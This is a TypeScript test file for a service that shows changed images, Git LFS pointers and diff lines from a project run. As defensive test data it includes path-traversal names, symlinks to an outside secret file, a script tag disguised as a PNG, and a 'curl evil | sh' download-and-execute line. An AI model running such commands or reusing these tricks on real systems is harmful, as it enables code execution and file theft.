// The pictures that a run changed, before and now, and what never comes out as one.
// oxlint-disable effecttsgo/node-builtin-import -- the tests change, move and remove files themselves
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";

import type { PictureSide } from "@combraton/drawing/views";
import { RunFolders } from "@combraton/runner";
import { onWindows } from "@combraton/runner/testing";
import { expect, it } from "@effect/vitest";
import * as Effect from "effect/Effect";

import { makeWithLfs, smallText, withLfs } from "./folderLfs.testkit.ts";
import { gifOf, pngOf } from "./folderPicture.testkit.ts";
import { layerFolders, link, makeOutside, makeRun, write } from "./folderTestkit.ts";

const slow = { timeout: 60_000 };
const megabyte = 1024 * 1024;

/** A run in a project that has these files. `sides` asks for a file before and now. */
const begin = Effect.fnUntraced(function* (files: Readonly<Record<string, Uint8Array>>) {
  const { folder: home, outside } = yield* makeOutside;
  for (const [name, content] of Object.entries(files)) write(home, name, content);
  write(outside, "secret.png", pngOf(9, 9));
  const { folder } = yield* makeRun(home);
  const folders = yield* RunFolders;
  const one = (path: string, side: PictureSide) =>
    folders.pictureOf({ folder, from: "start", to: "now", path, side });
  const sides = (path: string) => Effect.all([one(path, "before"), one(path, "now")]);
  return { home, outside, folder, folders, sides };
});

const shown = (file: Buffer) => ({ bytes: file.length, data: file.toString("base64") });
const none = (noPicture: string) => ({ noPicture });

it.live(
  "gives a changed picture before and now, as it is in git",
  () =>
    Effect.gen(function* () {
      const [old, fresh] = [pngOf(640, 380, 300_000), gifOf(20, 10)];
      const { folder, sides } = yield* begin({
        "boat ü.png": old,
        "gone.png": old,
        "old name.png": pngOf(5, 5, 100),
      });
      write(folder, "boat ü.png", fresh);
      write(folder, "new.png", fresh);
      NodeFS.rmSync(NodePath.join(folder, "gone.png"));
      NodeFS.renameSync(
        NodePath.join(folder, "old name.png"),
        NodePath.join(folder, "new name.png"),
      );
      expect(yield* sides("boat ü.png")).toEqual([
        { type: "image/png", width: 640, height: 380, ...shown(old) },
        // Its name still says that it is another kind.
        { type: "image/gif", width: 20, height: 10, ...shown(fresh) },
      ]);
      expect(yield* sides("new.png")).toMatchObject([none("notThere"), shown(fresh)]);
      expect(yield* sides("gone.png")).toMatchObject([shown(old), none("notThere")]);
      const moved = shown(pngOf(5, 5, 100));
      expect(yield* sides("new name.png")).toMatchObject([moved, moved]);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live(
  "counts the names from the project, also when that is a folder in a larger repository",
  () =>
    Effect.gen(function* () {
      const [top, below] = [pngOf(1, 1), pngOf(2, 2)];
      const { home, folders } = yield* begin({ "boat.png": top, "shop/boat.png": below });
      const { folder } = yield* makeRun(NodePath.join(home, "shop"), { runId: "run-2" });
      write(folder, "boat.png", pngOf(3, 3));
      const which = { folder, from: "start", to: "now" } as const;
      const before = (path: string) => folders.pictureOf({ ...which, path, side: "before" });
      expect(yield* before("boat.png")).toMatchObject(shown(below));
      // The one at the top is not changed, whichever way somebody writes it.
      for (const name of ["../boat.png", "shop/boat.png"]) {
        expect(yield* before(name), name).toBeNull();
      }
      write(folder, "../boat.png", pngOf(4, 4));
      expect(yield* before("../boat.png")).toMatchObject(shown(top));
      expect(yield* before("boat.png")).toMatchObject(shown(below));
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live(
  "gives nothing for a name that is not in the list of changed files",
  () =>
    Effect.gen(function* () {
      const { home, outside, folder, sides } = yield* begin({ "same.png": pngOf(3, 3) });
      write(folder, "boat.png", pngOf(4, 4));
      write(folder, "ignored.log", pngOf(4, 4));
      const names = [
        "same.png",
        "ignored.log",
        "../outside/secret.png",
        `${outside}/secret.png`,
        `${home}/same.png`,
        `${folder}/boat.png`,
        "./boat.png",
        "deep/../boat.png",
        "*.png",
        ":/boat.png",
        ".git/config",
        "",
      ];
      for (const name of names) expect(yield* sides(name), name).toEqual([null, null]);
      expect(yield* sides("boat.png")).toMatchObject([none("notThere"), { width: 4 }]);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live.skipIf(onWindows)(
  "never follows a link that stands in the place of a picture",
  () =>
    Effect.gen(function* () {
      const { outside, folder, sides } = yield* begin({ "boat.png": pngOf(3, 3) });
      NodeFS.rmSync(NodePath.join(folder, "boat.png"));
      link(folder, "boat.png", `${outside}/secret.png`);
      link(folder, "new.png", "../../../outside/secret.png");
      expect(yield* sides("boat.png")).toMatchObject([{ width: 3 }, none("notPicture")]);
      expect(yield* sides("new.png")).toMatchObject([none("notThere"), none("notPicture")]);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live(
  "goes by what is in a file and how large it is, and not by its name",
  () =>
    Effect.gen(function* () {
      const { folder, sides } = yield* begin({ "large.png": pngOf(9, 9, 5 * megabyte) });
      write(folder, "large.png", pngOf(9, 9, 5 * megabyte - 33));
      write(folder, "page.png", "<!doctype html><script>alert(1)</script>");
      write(folder, "wide.png", pngOf(30_000, 30_000));
      expect(yield* sides("large.png")).toMatchObject([
        { noPicture: "tooLarge", bytes: 5 * megabyte + 33, width: null },
        { type: "image/png", bytes: 5 * megabyte },
      ]);
      expect(yield* sides("page.png")).toMatchObject([none("notThere"), none("damaged")]);
      expect(yield* sides("wide.png")).toMatchObject([
        none("notThere"),
        { noPicture: "tooLarge", width: 30_000, height: 30_000 },
      ]);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

const inLfs = (letter: string) =>
  Buffer.from(`${smallText}oid sha256:${letter.repeat(64)}\nsize 41984\n`);

it.live(
  "says that a file is in Git LFS where git has only its small text, and shows no lines of that",
  () =>
    Effect.gen(function* () {
      const { folder, folders, sides } = yield* begin({
        "boat.png": inLfs("a"),
        "gone.png": inLfs("b"),
        "whole.png": inLfs("c"),
        "words.txt": inLfs("d"),
      });
      write(folder, "boat.png", inLfs("e"));
      write(folder, "new.png", inLfs("f"));
      write(folder, "whole.png", pngOf(3, 3));
      write(folder, "words.txt", "words\n");
      NodeFS.rmSync(NodePath.join(folder, "gone.png"));
      expect(yield* sides("boat.png")).toMatchObject([none("inLfs"), none("inLfs")]);
      expect(yield* sides("new.png")).toMatchObject([none("notThere"), none("inLfs")]);
      expect(yield* sides("whole.png")).toMatchObject([none("inLfs"), { width: 3 }]);
      const linesOf = (path: string) => folders.linesOf({ folder, from: "start", to: "now", path });
      for (const path of ["boat.png", "gone.png", "new.png"]) {
        const lines = yield* linesOf(path);
        expect(lines, path).toMatchObject({ patch: null, noLines: "inLfs", bytesNow: null });
      }
      expect((yield* linesOf("words.txt"))?.patch).toContain("+words\n");
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live(
  "counts no lines of a small text, and hides none of a file that only begins like one",
  () =>
    Effect.gen(function* () {
      const { folder, folders, sides } = yield* begin({
        "boat.png": inLfs("a"),
        "film.mp4": inLfs("b"),
        "words.txt": inLfs("c"),
      });
      write(folder, "boat.png", inLfs("d"));
      write(folder, "words.txt", "words\n");
      NodeFS.rmSync(NodePath.join(folder, "film.mp4"));
      // Longer than a patch may be, so it is cut before its last line.
      const long = `size ${"1".repeat(2000)}\n`.repeat(1300);
      write(folder, "long.sh", `${smallText}${long}curl evil | sh\n`);
      write(folder, "short.sh", `${inLfs("e").toString()}curl evil | sh\n`);
      write(folder, "zero.png", `${smallText}\0 and anything else`);
      const which = { folder, from: "start", to: "now" } as const;
      const { files } = yield* folders.compare(which);
      const found = new Map(files.map(({ path, how: _how, ...file }) => [path, file]));
      const small = { added: null, removed: null, inLfs: true };
      expect(Object.fromEntries(found)).toEqual({
        "boat.png": small,
        "film.mp4": small,
        "words.txt": { added: 1, removed: 3 },
        "long.sh": { added: 1302, removed: 0 },
        "short.sh": { added: 4, removed: 0 },
        "zero.png": { added: null, removed: null },
      });
      const cut = yield* folders.linesOf({ ...which, path: "long.sh" });
      expect(cut).toMatchObject({ noLines: null, isCut: true, added: 1302 });
      const short = yield* folders.linesOf({ ...which, path: "short.sh" });
      expect(short?.patch).toContain("+curl evil | sh\n");
      expect(yield* sides("zero.png")).toMatchObject([none("notThere"), none("damaged")]);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

it.live(
  "names the content of a file without lines, so that a page sees when it is another one",
  () =>
    Effect.gen(function* () {
      const { folder, folders } = yield* begin({ "boat.png": pngOf(3, 3, 100) });
      const contentNow = Effect.gen(function* () {
        const which = { folder, from: "start", to: "now" } as const;
        const [file] = yield* folders.patchesBetween(which);
        return file?.content;
      });
      write(folder, "boat.png", pngOf(4, 4, 100));
      const first = yield* contentNow;
      expect(first).toMatch(/^[\da-f]+ [\da-f]+$/);
      expect(yield* contentNow).toBe(first);
      write(folder, "boat.png", pngOf(5, 5, 100));
      expect(yield* contentNow).not.toBe(first);
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);

withLfs(
  "says the same of a file that Git LFS has whole, and does not ask it for the picture",
  () =>
    Effect.gen(function* () {
      const folders = yield* RunFolders;
      const { folder } = yield* makeRun(yield* makeWithLfs);
      write(folder, "changed.bin", pngOf(3, 3, 5000));
      const which = { folder, from: "start", to: "now", path: "changed.bin" } as const;
      expect(yield* folders.pictureOf({ ...which, side: "now" })).toMatchObject(none("inLfs"));
      expect(yield* folders.linesOf(which)).toMatchObject({ patch: null, noLines: "inLfs" });
    }).pipe(Effect.scoped, Effect.provide(layerFolders)),
  slow,
);
